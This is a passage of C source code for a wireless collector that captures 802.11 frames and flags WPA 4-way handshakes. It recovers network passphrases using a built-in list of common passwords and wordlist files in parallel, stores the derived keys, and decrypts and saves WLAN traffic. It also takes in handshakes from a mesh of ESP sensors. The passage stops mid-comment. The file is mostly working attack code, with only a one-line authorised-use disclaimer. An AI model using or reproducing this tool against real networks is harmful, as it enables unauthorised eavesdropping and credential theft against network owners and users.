/* wifi-collector.c
 *
 * Live WLAN collector built on the shared dot11 / crypto / store modules.
 *
 *   - captures 802.11 frames from a monitor-mode interface (AF_PACKET) or
 *     replays a pcap (--replay, for testing);
 *   - raises a MAJOR alert whenever an EAPOL 4-way handshake is observed;
 *   - recovers the passphrase by running each captured handshake against
 *     built-in common-password patterns first, then wordlist files from a
 *     directory, in parallel across a cracker thread pool;
 *   - stores recovered PMKs / session keys in the shared key store, so a known
 *     network is decrypted on sight without cracking again;
 *   - writes the decrypted WLAN frames to disk, rotating the output pcap every
 *     hour (or --rotate seconds);
 *   - shows a full-screen TUI of SSIDs, BSSIDs, handshakes and decrypts.
 *
 * Intended for monitoring networks you are authorised to test (your own lab,
 * an engagement with permission, research/CTF). Requires CAP_NET_RAW for live
 * capture, and the interface already in monitor mode (e.g. `iw dev wlan0
 * interface add mon0 type monitor && ip link set mon0 up`).
 */
#define _GNU_SOURCE
#include "crypto.h"
#include "store.h"
#include "dot11.h"
#include "netlink80211.h"
#include "crack.h"           /* wd_url_decode */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <ctype.h>
#include <stdint.h>
#include <stdarg.h>
#include <errno.h>
#include <time.h>
#include <unistd.h>
#include <fcntl.h>
#include <dirent.h>
#include <signal.h>
#include <termios.h>
#include <poll.h>
#include <pthread.h>
#include <stdatomic.h>
#include <sys/ioctl.h>
#include <sys/stat.h>
#include <sys/socket.h>

#ifdef __linux__
#include <netinet/in.h>         /* htons */
#include <net/if.h>             /* if_nametoindex */
#include <netpacket/packet.h>   /* struct sockaddr_ll */
#include <net/ethernet.h>       /* ETH_P_ALL */
#ifndef ARPHRD_IEEE80211
#define ARPHRD_IEEE80211 801
#endif
#ifndef ARPHRD_IEEE80211_PRISM
#define ARPHRD_IEEE80211_PRISM 802
#endif
#ifndef ARPHRD_IEEE80211_RADIOTAP
#define ARPHRD_IEEE80211_RADIOTAP 803
#endif
#endif

/* ================================================================== */
/* options                                                            */
/* ================================================================== */
static struct {
    const char *iface;      /* -i live */
    const char *replay;     /* -r pcap */
    const char *outdir;     /* -w */
    const char *wordlist_dir;/* -W */
    const char *store_path;
    int   use_store;
    int   threads;
    int   rotate_secs;
    int   no_tui;
    int   patterns_only;
    int   no_patterns;
    int   url_decode;       /* --url-decode: percent-decode wordlist entries */
    int   lock_freq;        /* -c: lock to this frequency (MHz), 0 = hop */
    int   band;             /* --band: WIFI_BAND_* to scope hopping */
    int   dwell_ms;         /* --dwell: per-channel dwell while hopping */
    int   smart_dwell;      /* --smart-dwell: linger longer on busier channels */
    int   strict_channel;   /* --strict-channel: with -c, drop beacon-confirmed off-channel APs */
    const char *raw_out;    /* -o: write the whole raw (still-encrypted) capture to this pcap */
    uint8_t bssid[32][6]; int n_bssid; /* --bssid: only keep frames involving these BSSIDs */
    const char *coordinator;   /* --coordinator: serial dev of the USB-connected coordinator ESP */
    const char *oui_path;      /* --oui: override the OUI vendor database path */
    int   chan_list[128]; int n_chan;  /* --channels: explicit hop set (MHz) */
    double replay_speed;    /* 0 = as fast as possible */
} opt = { .outdir="wifi-captures", .use_store=1, .threads=0, .rotate_secs=3600,
          .band=WIFI_BAND_ANY, .dwell_ms=250, .replay_speed=0 };

static _Atomic int g_cur_freq;   /* current capture frequency, for the TUI */

/* Per-2.4GHz-channel frame tally (channels 1..13), for the smart-dwell hint we
 * push to the ESP mesh. Bumped in the frame path, decayed each time it's sent. */
static _Atomic unsigned g_chan_frames[16];
static int freq_to_chan(int f);   /* defined later; needed by the frame path */

/* ---- ESP sensor mesh ("coordinator") state ---- */
#define MAXESP 32
typedef struct {
    char     mac[13];        /* 12 hex chars + nul; "" = empty slot */
    int      ch;             /* channel this node is parked on */
    char     state[12];      /* "sniff","scan","idle",... (from the node) */
    unsigned hs;             /* handshakes this node has reported */
    unsigned up;             /* node uptime seconds (as reported) */
    time_t   seen;           /* last time we heard from it (local clock) */
} esp_node;
static esp_node g_esp[MAXESP]; static int g_nesp;   /* under g_lock */
static char g_esp_chans[64];                         /* roster's channel summary, under g_lock */
static _Atomic int g_pin_freq;        /* !=0: hopper/lock pins here (set by the lock prompt) */
static _Atomic int g_prompt_freq;     /* !=0: TUI is asking whether to pin collection here */
static char g_prompt_ssid[40];        /* SSID for that prompt, under g_lock */
static uint8_t g_prompt_bssid[6];     /* BSSID for that prompt, under g_lock: the lock
                                       * channel is re-resolved from this AP's broadcast-
                                       * confirmed channel, not a frozen/stale value */

/* ================================================================== */
/* shared state (g_lock)                                              */
/* ================================================================== */
static pthread_mutex_t g_lock = PTHREAD_MUTEX_INITIALIZER;

#define MAXNET 512
#define MAXHS  2048
#define MAXKEY 8192
#define MAXLOG 256

typedef struct {
    uint8_t bssid[6];
    uint8_t ssid[32]; int ssid_len;
    uint8_t akm, pairwise, group; int sae;
    int have_hs, cracked, crack_queued, crack_exhausted, alerted, from_coordinator;
    uint8_t pmk[32];
    uint64_t beacons, data_frames, enc_frames, dec_frames, crack_tried;
    char pass[64];          /* recovered passphrase, if any */
    int  freq;              /* MHz: the AP's channel */
    int  freq_locked;       /* 1 = freq came from a beacon IE (authoritative) */
    time_t first_seen, last_seen;
} net_t;
static net_t nets[MAXNET]; static int n_nets;

/* --strict-channel: when locked to one channel (-c), an AP whose own beacon
 * says it lives on a different channel is an adjacent-channel neighbour bleeding
 * into our radio, not traffic on our channel. Only beacon-confirmed channels
 * (freq_locked) are filtered; frames with no channel info can't be attributed.
 * Call under g_lock (reads nt fields set by the frame path). */
static inline int net_off_channel(const net_t *nt)
{
    return opt.strict_channel && opt.lock_freq &&
           nt->freq_locked && nt->freq != opt.lock_freq;
}

typedef struct {
    uint8_t bssid[6], sta[6];
    uint8_t anonce[32], snonce[32];
    int have_anonce, have_snonce, have_mic, have_m3, complete, used;
    int ver, akm;
    uint8_t *mic_frame; size_t mic_len; uint8_t mic[16];
    uint8_t *m3_keydata; size_t m3_keydata_len; uint8_t m3_key_iv[16]; int m3_encrypted;
} hs_t;
static hs_t hss[MAXHS]; static int n_hss;

typedef struct { uint8_t bssid[6], sta[6]; uint8_t akm, cipher; uint8_t tk[32]; } ukey_t;
static ukey_t ukeys[MAXKEY]; static int n_ukeys;
typedef struct { uint8_t bssid[6]; uint8_t idx, cipher, gtk_len; uint8_t gtk[32]; } gkey_t;
static gkey_t gkeys[MAXKEY]; static int n_gkeys;

/* known PMKs (from the store) to verify handshakes without cracking */
typedef struct { uint8_t ssid[32]; int ssid_len; uint8_t pmk[32]; uint8_t akm; } kpmk_t;
static kpmk_t kpmks[512]; static int n_kpmks;

/* log ring + alert line */
static char logbuf[MAXLOG][160]; static int log_head, log_count;
static char alert_line[200];
static time_t alert_time;

/* stats */
static atomic_ullong st_captured, st_dropped, st_decrypted, st_written, st_filtered;
static atomic_ullong crack_tried_total;
static atomic_int keys_changed;   /* bumped when a new key is installed */
static time_t start_time;
/* Lock-free atomic so cross-thread reads are race-free (TSAN-clean) while still
 * being safe to set from the signal handler. */
static _Atomic sig_atomic_t g_quit;

static wd_store store;

/* ------------------------------------------------------------------ */
static void log_add(const char *fmt, ...)
{
    char line[160]; time_t t = time(NULL); struct tm tm; localtime_r(&t, &tm);
    int n = snprintf(line, sizeof(line), "%02d:%02d:%02d ", tm.tm_hour, tm.tm_min, tm.tm_sec);
    va_list ap; va_start(ap, fmt); vsnprintf(line + n, sizeof(line) - n, fmt, ap); va_end(ap);
    pthread_mutex_lock(&g_lock);
    snprintf(logbuf[log_head], sizeof(logbuf[0]), "%s", line);
    log_head = (log_head + 1) % MAXLOG; if (log_count < MAXLOG) log_count++;
    pthread_mutex_unlock(&g_lock);
    if (opt.no_tui) { fputs(line, stdout); fputc('\n', stdout); fflush(stdout); }
}
static void alert_set(const char *fmt, ...)
{
    char line[200]; va_list ap; va_start(ap, fmt); vsnprintf(line, sizeof(line), fmt, ap); va_end(ap);
    pthread_mutex_lock(&g_lock);
    snprintf(alert_line, sizeof(alert_line), "%s", line); alert_time = time(NULL);
    pthread_mutex_unlock(&g_lock);
    log_add("** %s", line);
}

static void macfmt(const uint8_t m[6], char *o){sprintf(o,"%02x:%02x:%02x:%02x:%02x:%02x",m[0],m[1],m[2],m[3],m[4],m[5]);}
static void ssidfmt(const uint8_t *s,int l,char *o){int j=0;for(int i=0;i<l&&j<32;i++)o[j++]=(s[i]>=32&&s[i]<127)?s[i]:'.';o[j]=0;}
/* parse "aa:bb:cc:dd:ee:ff" (or '-' separators) into 6 bytes; 0 on success */
static int parse_mac(const char *s, uint8_t out[6])
{
    unsigned v[6];
    if (sscanf(s, "%2x:%2x:%2x:%2x:%2x:%2x", &v[0],&v[1],&v[2],&v[3],&v[4],&v[5]) != 6 &&
        sscanf(s, "%2x-%2x-%2x-%2x-%2x-%2x", &v[0],&v[1],&v[2],&v[3],&v[4],&v[5]) != 6)
        return -1;
    for (int i = 0; i < 6; i++) out[i] = (uint8_t)v[i];
    return 0;
}

/* ------------------------------------------------------------------ */
/* OUI vendor lookup                                                  */
/*                                                                    */
/* The first three bytes of a MAC are the IEEE-assigned OUI. We load a */
/* vendor table from whatever OUI database the system already ships    */
/* (no network, no new dependency) into a small open-addressed hash    */
/* keyed by the 24-bit OUI. Lookups mask off the locally-administered  */
/* bit (bit 0x02 of the first octet): a registered OUI always has that */
/* bit clear, so a BSSID with it set — a randomised or virtual/multi-  */
/* BSSID address — never matches as-is, but clearing it often reveals  */
/* the real vendor the address was derived from. When that happens we  */
/* flag the match as locally administered so it reads as a hint, not a */
/* certainty.                                                          */
/* ------------------------------------------------------------------ */
#define OUI_HASH_BITS 18                 /* 262144 slots, ~40k-200k entries */
#define OUI_HASH_SIZE (1u << OUI_HASH_BITS)
typedef struct { uint32_t oui; char *name; } oui_ent;   /* oui==0xFFFFFFFF: empty */
static oui_ent *oui_tab;                 /* NULL until oui_load() succeeds */
static int      oui_count;

static inline uint32_t oui_hash(uint32_t k)
{
    k *= 2654435761u;                    /* Knuth multiplicative */
    return (k >> (32 - OUI_HASH_BITS)) & (OUI_HASH_SIZE - 1);
}
static void oui_put(uint32_t oui, const char *name)
{
    uint32_t i = oui_hash(oui);
    for (;; i = (i + 1) & (OUI_HASH_SIZE - 1)) {
        if (oui_tab[i].oui == 0xFFFFFFFFu) {         /* empty -> insert */
            oui_tab[i].oui = oui; oui_tab[i].name = strdup(name);
            if (oui_tab[i].name) oui_count++;
            return;
        }
        if (oui_tab[i].oui == oui) return;           /* keep first seen */
    }
}
static const char *oui_get(uint32_t oui)
{
    if (!oui_tab) return NULL;
    for (uint32_t i = oui_hash(oui); oui_tab[i].oui != 0xFFFFFFFFu;
         i = (i + 1) & (OUI_HASH_SIZE - 1))
        if (oui_tab[i].oui == oui) return oui_tab[i].name;
    return NULL;
}

/* Vendor for a MAC, masking the locally-administered bit. Sets *laa to 1 when
 * that bit was set (so the match came from the de-randomised OUI). NULL if
 * unknown or no table loaded. */
static const char *oui_vendor(const uint8_t mac[6], int *laa)
{
    if (laa) *laa = (mac[0] & 0x02) ? 1 : 0;
    uint32_t oui = ((uint32_t)(mac[0] & ~0x02u) << 16) |
                   ((uint32_t)mac[1] << 8) | mac[2];
    return oui_get(oui);
}

/* trim trailing whitespace/newline in place */
static void rstrip(char *s)
{
    size_t n = strlen(s);
    while (n && (s[n-1]=='\n'||s[n-1]=='\r'||s[n-1]==' '||s[n-1]=='\t')) s[--n]=0;
}

/* Load the vendor table from the first OUI database found. Understands the
 * nmap "AABBCC Vendor" format and the IEEE oui.txt "AABBCC   (base 16)\tVendor"
 * format. Best-effort: on any failure the feature is simply disabled. */
static void oui_load(void)
{
    static const char *paths[] = {
        "/usr/share/nmap/nmap-mac-prefixes",
        "/usr/share/ieee-data/oui.txt",
        "/var/lib/ieee-data/oui.txt",
        "/usr/share/misc/oui.txt",
        "/usr/share/hwdata/oui.txt",
        "/usr/share/wireshark/manuf",
        NULL
    };
    const char *path = NULL; FILE *f = NULL;
    if (opt.oui_path && *opt.oui_path) { path = opt.oui_path; f = fopen(path, "r"); }
    for (int i = 0; !f && paths[i]; i++) { path = paths[i]; f = fopen(path, "r"); }
    if (!f) { log_add("OUI: no vendor database found; BSSID vendor hidden"); return; }

    oui_tab = malloc((size_t)OUI_HASH_SIZE * sizeof(*oui_tab));
    if (!oui_tab) { fclose(f); return; }
    for (uint32_t i = 0; i < OUI_HASH_SIZE; i++) { oui_tab[i].oui = 0xFFFFFFFFu; oui_tab[i].name = NULL; }

    char line[512];
    while (fgets(line, sizeof(line), f)) {
        if (line[0] == '#' || line[0] == '\n') continue;
        /* need 6 hex at the start */
        int hex = 1;
        for (int i = 0; i < 6; i++)
            if (!isxdigit((unsigned char)line[i])) { hex = 0; break; }
        if (!hex) continue;
        uint32_t oui = (uint32_t)strtoul((char[]){line[0],line[1],line[2],line[3],line[4],line[5],0}, NULL, 16);

        const char *name = NULL;
        char *b16 = strstr(line, "(base 16)");
        if (b16) {                                   /* IEEE oui.txt */
            name = b16 + 9;
        } else if (line[6] == ' ' || line[6] == '\t') { /* nmap-style */
            name = line + 7;
        } else continue;                              /* e.g. "00-22-72  (hex)" */
        while (*name == ' ' || *name == '\t') name++;
        if (!*name) continue;
        char tmp[256]; snprintf(tmp, sizeof(tmp), "%s", name); rstrip(tmp);
        if (tmp[0]) oui_put(oui, tmp);
    }
    fclose(f);
    log_add("OUI: loaded %d vendors from %s", oui_count, path);
}

/* ------------------------------------------------------------------ */
/* table accessors (g_lock held by caller)                            */
/* ------------------------------------------------------------------ */
static net_t *net_get(const uint8_t b[6])
{
    for (int i=0;i<n_nets;i++) if(!memcmp(nets[i].bssid,b,6)) return &nets[i];
    if (n_nets>=MAXNET) return NULL;
    net_t *n=&nets[n_nets++]; memset(n,0,sizeof(*n)); memcpy(n->bssid,b,6);
    n->first_seen=n->last_seen=time(NULL); n->akm=2; return n;
}
static hs_t *hs_get(const uint8_t b[6],const uint8_t s[6])
{
    for (int i=0;i<n_hss;i++) if(!memcmp(hss[i].bssid,b,6)&&!memcmp(hss[i].sta,s,6)) return &hss[i];
    if (n_hss>=MAXHS) return NULL;
    hs_t *h=&hss[n_hss++]; memset(h,0,sizeof(*h)); memcpy(h->bssid,b,6); memcpy(h->sta,s,6);
    h->akm=2; return h;
}
static void add_ukey(const uint8_t b[6],const uint8_t s[6],uint8_t akm,uint8_t cipher,const uint8_t tk[32])
{
    for (int i=0;i<n_ukeys;i++) if(!memcmp(ukeys[i].bssid,b,6)&&!memcmp(ukeys[i].sta,s,6)&&!memcmp(ukeys[i].tk,tk,32)) return;
    if (n_ukeys>=MAXKEY) return;
    ukey_t *u=&ukeys[n_ukeys++]; memcpy(u->bssid,b,6); memcpy(u->sta,s,6); u->akm=akm; u->cipher=cipher; memcpy(u->tk,tk,32);
}
static void add_gkey(const uint8_t b[6],uint8_t idx,uint8_t cipher,const uint8_t *gtk,uint8_t glen)
{
    for (int i=0;i<n_gkeys;i++) if(!memcmp(gkeys[i].bssid,b,6)&&gkeys[i].idx==idx&&gkeys[i].gtk_len==glen&&!memcmp(gkeys[i].gtk,gtk,glen)) return;
    if (n_gkeys>=MAXKEY) return;
    gkey_t *g=&gkeys[n_gkeys++]; memcpy(g->bssid,b,6); g->idx=idx; g->cipher=cipher; memcpy(g->gtk,gtk,glen); g->gtk_len=glen;
}

/* ================================================================== */
/* crack subsystem                                                    */
/* ================================================================== */
static pthread_mutex_t crack_lock = PTHREAD_MUTEX_INITIALIZER;
static pthread_cond_t  crack_cond = PTHREAD_COND_INITIALIZER;

/* A fully-formed crack job snapshot (built by the processor, copied into the
 * queue so cracker threads never need g_lock to start work). */
typedef struct {
    int active, net_idx;
    uint8_t bssid[6], sta[6], anonce[32], snonce[32], mic[16];
    uint8_t micframe[512]; size_t miclen; int ver, akm;
    uint8_t ssid[32]; int ssid_len;
    /* candidate producer (valid while active) */
    int phase;            /* 0 = builtin patterns, 1 = files */
    size_t pat_idx;
    char **files; int nfiles, file_i;
    FILE *fp;
    int solved;
    uint64_t tried;
} job_t;

static job_t cqueue[MAXNET]; static int cq_head, cq_tail, cq_count;
static job_t current;       /* the job all cracker threads share */
static _Atomic int crack_running;  /* mirror of current.active for the TUI (lock-free read) */

/* most common Wi-Fi passphrases / patterns, highest-probability first */
static const char *patterns[] = {
    "password","12345678","123456789","1234567890","0000000000","00000000",
    "11111111","1234512345","123123123","987654321","qwertyuiop","password1",
    "iloveyou","abcdefgh","aaaaaaaa","1q2w3e4r","qwerty123","q1w2e3r4",
    "zxcvbnm","asdfghjkl","1qaz2wsx","password123","admin123","welcome1",
    "letmein123","changeme","internet","wireless","superman","football",
    "babygirl","princess","sunshine","iloveyou1","computer","freedom1",
    "whatever","trustno1","dragon123","monkey123","passw0rd","P@ssw0rd",
    "qazwsxedc","1q2w3e4r5t","102030405060","147258369","159357456",
    "7777777777","123321123","abc12345","a1b2c3d4","target123",
    "homewifi1","mypassword","wifipassword","networkkey","default1",
    /* common all-digit sequences */
    "01234567","12345670","88888888","66666666","12341234","55555555",
    "99999999","10101010","12121212","56565656","13131313","11223344",
};
enum { N_PATTERNS = (int)(sizeof(patterns)/sizeof(patterns[0])) };

/* fill up to max candidates into out (each a char[64]); return count, 0 at end */
static int cand_next_batch(char out[][64], int max)
{
    int n = 0;
    pthread_mutex_lock(&crack_lock);
    while (n < max && !current.solved) {
        if (current.phase == 0) {
            if (!opt.no_patterns && current.pat_idx < (size_t)N_PATTERNS) {
                snprintf(out[n], 64, "%s", patterns[current.pat_idx++]);
                n++; continue;
            }
            current.phase = 1; current.file_i = 0; current.fp = NULL;
            if (opt.patterns_only) break;
        }
        if (current.phase == 1) {
            if (!current.fp) {
                if (current.file_i >= current.nfiles) break;      /* exhausted */
                current.fp = fopen(current.files[current.file_i], "r");
                if (!current.fp) { current.file_i++; continue; }
            }
            char line[256];
            if (!fgets(line, sizeof(line), current.fp)) { fclose(current.fp); current.fp=NULL; current.file_i++; continue; }
            size_t l = strlen(line);
            while (l && (line[l-1]=='\n'||line[l-1]=='\r')) line[--l]=0;
            if (opt.url_decode) { char d[256]; if (wd_url_decode(line,d,sizeof(d))>=0) { memcpy(line,d,strlen(d)+1); l=strlen(line); } }
            if (l < 8 || l > 63) continue;                /* WPA passphrase length */
            memcpy(out[n], line, l+1);
            n++;
        }
    }
    pthread_mutex_unlock(&crack_lock);
    return n;
}

/* verify one passphrase against the active job; returns 1 on match */
static int try_pass(const job_t *j, const char *pass, uint8_t pmk_out[32])
{
    uint8_t pmk[32], ptk[64], mic[16];
    if (wd_pbkdf2_pmk(pass, j->ssid, j->ssid_len, pmk) != 0) return 0;
    wd_derive_ptk(pmk, j->akm ? j->akm : WD_AKM_PSK, j->bssid, j->sta,
                  j->anonce, j->snonce, ptk, 64);
    wd_eapol_mic(j->ver, ptk, j->micframe, j->miclen, mic);
    if (memcmp(mic, j->mic, 16) != 0) return 0;
    memcpy(pmk_out, pmk, 32);
    return 1;
}

char **g_wordfiles = NULL; int g_nwordfiles = 0;

static void install_pmk_and_keys(int net_idx, const uint8_t pmk[32], const char *pass);

/* cracker thread: load a queued job, then split the candidate space with peers */
static void *crack_worker(void *arg)
{
    (void)arg;
    char batch[128][64];
    for (;;) {
        char loaded_ssid[40] = "";
        pthread_mutex_lock(&crack_lock);
        while (!current.active && !g_quit) {
            if (cq_count > 0) {
                current = cqueue[cq_head]; cq_head=(cq_head+1)%MAXNET; cq_count--;
                current.active = 1; current.solved = 0; current.tried = 0;
                current.phase = 0; current.pat_idx = 0; current.file_i = 0; current.fp = NULL;
                current.files = g_wordfiles; current.nfiles = g_nwordfiles;
                ssidfmt(current.ssid, current.ssid_len, loaded_ssid);
                atomic_store(&crack_running, 1);
                pthread_cond_broadcast(&crack_cond);
                break;
            }
            pthread_cond_wait(&crack_cond, &crack_lock);
        }
        int have_job = current.active;        /* snapshot under the lock */
        pthread_mutex_unlock(&crack_lock);
        if (g_quit) break;
        if (loaded_ssid[0]) log_add("cracking \"%s\" ...", loaded_ssid);
        if (!have_job) continue;

        int got = cand_next_batch(batch, 128);
        if (got == 0) {                                  /* candidate space exhausted */
            pthread_mutex_lock(&crack_lock);
            int report = (current.active && !current.solved);
            char ss[40]; int ni = current.net_idx; uint64_t tried = current.tried;
            if (report) { ssidfmt(current.ssid, current.ssid_len, ss); current.active = 0; atomic_store(&crack_running, 0); }
            pthread_mutex_unlock(&crack_lock);
            if (report) {
                (void)tried;
                pthread_mutex_lock(&g_lock); if(ni>=0&&ni<n_nets) nets[ni].crack_exhausted=1; pthread_mutex_unlock(&g_lock);
                log_add("exhausted candidates for \"%s\" (passphrase not found)", ss);
                pthread_cond_broadcast(&crack_cond);
            }
            continue;
        }
        uint8_t pmk[32]; int hit = -1;
        for (int i=0;i<got;i++) if (try_pass(&current, batch[i], pmk)) { hit=i; break; }
        atomic_fetch_add(&crack_tried_total, got);

        pthread_mutex_lock(&crack_lock);
        current.tried += got;
        uint64_t jt = current.tried; int ni = current.net_idx;
        int do_install = 0; char foundpass[64] = "";
        if (hit >= 0 && !current.solved) { current.solved = 1; current.active = 0; atomic_store(&crack_running, 0); do_install = 1; snprintf(foundpass,sizeof(foundpass),"%s",batch[hit]); }
        pthread_mutex_unlock(&crack_lock);
        pthread_mutex_lock(&g_lock); if(ni>=0&&ni<n_nets) nets[ni].crack_tried=jt; pthread_mutex_unlock(&g_lock);
        if (do_install) { install_pmk_and_keys(ni, pmk, foundpass); pthread_cond_broadcast(&crack_cond); }
    }
    return NULL;
}

/* enqueue a fully-formed job (caller must NOT hold g_lock) */
static void enqueue_crack(const job_t *j)
{
    pthread_mutex_lock(&crack_lock);
    if (cq_count < MAXNET) { cqueue[cq_tail]=*j; cq_tail=(cq_tail+1)%MAXNET; cq_count++; }
    pthread_cond_broadcast(&crack_cond);
    pthread_mutex_unlock(&crack_lock);
}

/* ================================================================== */
/* key derivation after a PMK is known (crack hit or store hit)       */
/* ================================================================== */
static void derive_session_keys(int ni, const uint8_t pmk[32])
{
    /* g_lock held */
    net_t *nt = &nets[ni];
    for (int i=0;i<n_hss;i++) {
        hs_t *h=&hss[i];
        if (memcmp(h->bssid,nt->bssid,6) || !h->complete) continue;
        uint8_t ptk[64];
        wd_derive_ptk(pmk, nt->akm?nt->akm:WD_AKM_PSK, h->bssid, h->sta, h->anonce, h->snonce, ptk, 64);
        uint8_t cipher = nt->pairwise?nt->pairwise:WD_CIPHER_CCMP;
        add_ukey(h->bssid,h->sta,nt->akm,cipher,ptk+32);
        wd_store_put_ptk(&store,h->bssid,h->sta,nt->akm,cipher,ptk,ptk+16,ptk+32,1);
        /* GTK from M3 */
        if (h->have_m3 && h->m3_keydata_len) {
            uint8_t kd[512]; size_t kl=h->m3_keydata_len; if(kl>sizeof(kd))kl=sizeof(kd);
            int ok=1;
            if (h->m3_encrypted) {
                if (h->ver==WD_KDV_V1_MD5) wd_rc4_keydata(h->m3_key_iv,ptk+16,h->m3_keydata,kl,kd);
                else { if(wd_aes_unwrap(ptk+16,16,h->m3_keydata,kl,kd)!=0) ok=0; else kl-=8; }
            } else memcpy(kd,h->m3_keydata,kl);
            if (ok&&kl) {
                uint8_t idx=0,gtk[32],glen=0;
                if (dot11_extract_gtk(kd,kl,&idx,gtk,&glen)==0&&glen) {
                    uint8_t gc = nt->group?nt->group:cipher;
                    add_gkey(h->bssid,idx,gc,gtk,glen);
                    wd_store_put_gtk(&store,h->bssid,idx,gc,gtk,glen);
                }
            }
        }
    }
}

/* Offer to pin local collection onto a coordinator-sourced AP. The channel
 * itself is NOT frozen here: we record the BSSID and re-resolve the channel
 * from this AP's broadcast-confirmed channel (nt->freq, set authoritatively by
 * beacons/SEEN) at prompt-display and lock time. An ESP sensor hops, and the
 * channel it reports alongside a handshake is often stale by the time it gets
 * to us, so it must never decide the lock. g_lock held by the caller. */
static void offer_channel_lock(const net_t *nt, const char *ss)
{
    if (!(nt->from_coordinator && opt.iface && !opt.replay && nt->freq && !atomic_load(&g_pin_freq)))
        return;
    memcpy(g_prompt_bssid, nt->bssid, 6);
    atomic_store(&g_prompt_freq, nt->freq);
    snprintf(g_prompt_ssid, sizeof(g_prompt_ssid), "%s", ss);
}

static void install_pmk_and_keys(int net_idx, const uint8_t pmk[32], const char *pass)
{
    char ss[40], bs[18];
    pthread_mutex_lock(&g_lock);
    net_t *nt=&nets[net_idx];
    nt->cracked=1; memcpy(nt->pmk,pmk,32);
    if (pass) snprintf(nt->pass,sizeof(nt->pass),"%s",pass);
    ssidfmt(nt->ssid,nt->ssid_len,ss); macfmt(nt->bssid,bs);
    if (nt->ssid_len) wd_store_put_pmk(&store,nt->ssid,nt->ssid_len,nt->akm,pmk);
    /* a solved handshake no longer needs re-cracking: mark it, fill its SSID */
    for (uint32_t i=0;i<store.n_hs;i++)
        if (!memcmp(store.hs[i].bssid,nt->bssid,6)) {
            store.hs[i].flags |= WD_HS_SOLVED;
            if (!store.hs[i].ssid_len && nt->ssid_len) {
                store.hs[i].ssid_len=nt->ssid_len; memcpy(store.hs[i].ssid,nt->ssid,nt->ssid_len);
            }
        }
    derive_session_keys(net_idx, pmk);
    /* a coordinator-sourced network just became crackable on another channel:
     * offer to pin local collection onto it (answered in the main loop). */
    offer_channel_lock(nt, ss);
    pthread_mutex_unlock(&g_lock);
    atomic_store(&keys_changed, 1);
    if (pass) alert_set("CRACKED  \"%s\" (%s)  passphrase: %s", ss, bs, pass);
    else      alert_set("KEYED    \"%s\" (%s)  from stored PMK", ss, bs);
}

/* try known PMKs (from the store) against a just-completed handshake */
static int try_known_pmks(int net_idx)
{
    /* g_lock held */
    net_t *nt=&nets[net_idx];
    if (!nt->ssid_len) return 0;
    hs_t *use=NULL;
    for (int i=0;i<n_hss;i++) if(!memcmp(hss[i].bssid,nt->bssid,6)&&hss[i].complete){use=&hss[i];break;}
    if (!use) return 0;
    for (int k=0;k<n_kpmks;k++) {
        if (kpmks[k].ssid_len!=nt->ssid_len || memcmp(kpmks[k].ssid,nt->ssid,nt->ssid_len)) continue;
        uint8_t ptk[64],mic[16];
        wd_derive_ptk(kpmks[k].pmk, nt->akm?nt->akm:WD_AKM_PSK, use->bssid,use->sta,use->anonce,use->snonce,ptk,64);
        wd_eapol_mic(use->ver, ptk, use->mic_frame, use->mic_len, mic);
        if (memcmp(mic,use->mic,16)==0) {
            nt->cracked=1; memcpy(nt->pmk,kpmks[k].pmk,32);
            derive_session_keys(net_idx, kpmks[k].pmk);
            return 1;
        }
    }
    return 0;
}

/* ================================================================== */
/* ESP sensor mesh ("coordinator"): ingest from the USB coordinator ESP  */
/* ------------------------------------------------------------------ */
/* Line protocol (one record per '\n'-terminated line, see            */
/* firmware/PROTOCOL.md). Binary blobs are lowercase hex; SSIDs are    */
/* hex so they can hold spaces/arbitrary bytes.                        */
/*   ROSTER n=<count> chans=<csv>      begin a fresh node snapshot     */
/*   NODE mac=<hex12> ch=<n> state=<s> hs=<n> up=<secs>                 */
/*   SEEN bssid=<hex12> ssid=<hex> ch=<n>                              */
/*   HS bssid=<hex12> sta=<hex12> ssid=<hex> ch=<n> ver=<n>            */
/*      anonce=<hex64> snonce=<hex64> mic=<hex32> eapol=<hex>          */
/*   LOG <free text>                                                   */
/* ================================================================== */
static int hx1(int c){ if(c>='0'&&c<='9')return c-'0'; c|=0x20; if(c>='a'&&c<='f')return c-'a'+10; return -1; }
/* decode consecutive hex pairs into out (stops at first non-hex / space);
 * returns bytes decoded, or -1 if an odd/garbled leading nibble is seen. */
static int unhex(const char *s, uint8_t *out, int max)
{
    int n=0;
    while (s[0] && s[1] && s[0]!=' ' && n<max) {
        int a=hx1(s[0]), b=hx1(s[1]);
        if (a<0||b<0) { return n ? n : -1; }
        out[n++]=(uint8_t)((a<<4)|b); s+=2;
    }
    return n;
}
/* find "key=" as a space-delimited token; return pointer to its value */
static const char *field(const char *line, const char *key)
{
    size_t kl=strlen(key);
    for (const char *p=line; *p; ) {
        if (!strncmp(p,key,kl) && p[kl]=='=') return p+kl+1;
        while (*p && *p!=' ') p++;
        while (*p==' ') p++;
    }
    return NULL;
}
static int field_int(const char *line, const char *key, int def)
{
    const char *v=field(line,key); return v ? atoi(v) : def;
}

/* HS line: register the handshake, store it, and crack it (or key it from a
 * stored PMK). Mirrors the live EAPOL path in process_frame(). */
static void coordinator_hs(const char *a)
{
    const char *fb=field(a,"bssid"), *fs=field(a,"sta"), *fss=field(a,"ssid");
    const char *fan=field(a,"anonce"), *fsn=field(a,"snonce"), *fmic=field(a,"mic"), *feap=field(a,"eapol");
    if (!fb||!fs||!fan||!fsn||!fmic||!feap) return;
    uint8_t bssid[6],sta[6],anonce[32],snonce[32],mic[16],ssid[32],eapol[512];
    if (unhex(fb,bssid,6)!=6 || unhex(fs,sta,6)!=6) return;
    if (unhex(fan,anonce,32)!=32 || unhex(fsn,snonce,32)!=32 || unhex(fmic,mic,16)!=16) return;
    int ssid_len = fss ? unhex(fss,ssid,32) : 0; if (ssid_len<0) ssid_len=0;
    int eapol_len = unhex(feap,eapol,(int)sizeof(eapol)); if (eapol_len<=0) return;
    int ch  = field_int(a,"ch",0);
    int ver = field_int(a,"ver",2);
    int freq = ch ? wifi_chan_to_freq(ch) : 0;

    job_t jb; int enqueue=0, keyed=0; char ss[40], bs[18];
    pthread_mutex_lock(&g_lock);
    net_t *nt=net_get(bssid);
    if (!nt) { pthread_mutex_unlock(&g_lock); return; }
    nt->from_coordinator=1; nt->have_hs=1; nt->last_seen=time(NULL);
    if (ssid_len && !nt->ssid_len) { memcpy(nt->ssid,ssid,ssid_len); nt->ssid_len=ssid_len; }
    /* The channel the sensor tags onto a handshake is unreliable: sensors hop,
     * and by the time a full 4-way handshake is captured and reported the board
     * may be off the AP's channel. Use it only to fill a still-unknown channel,
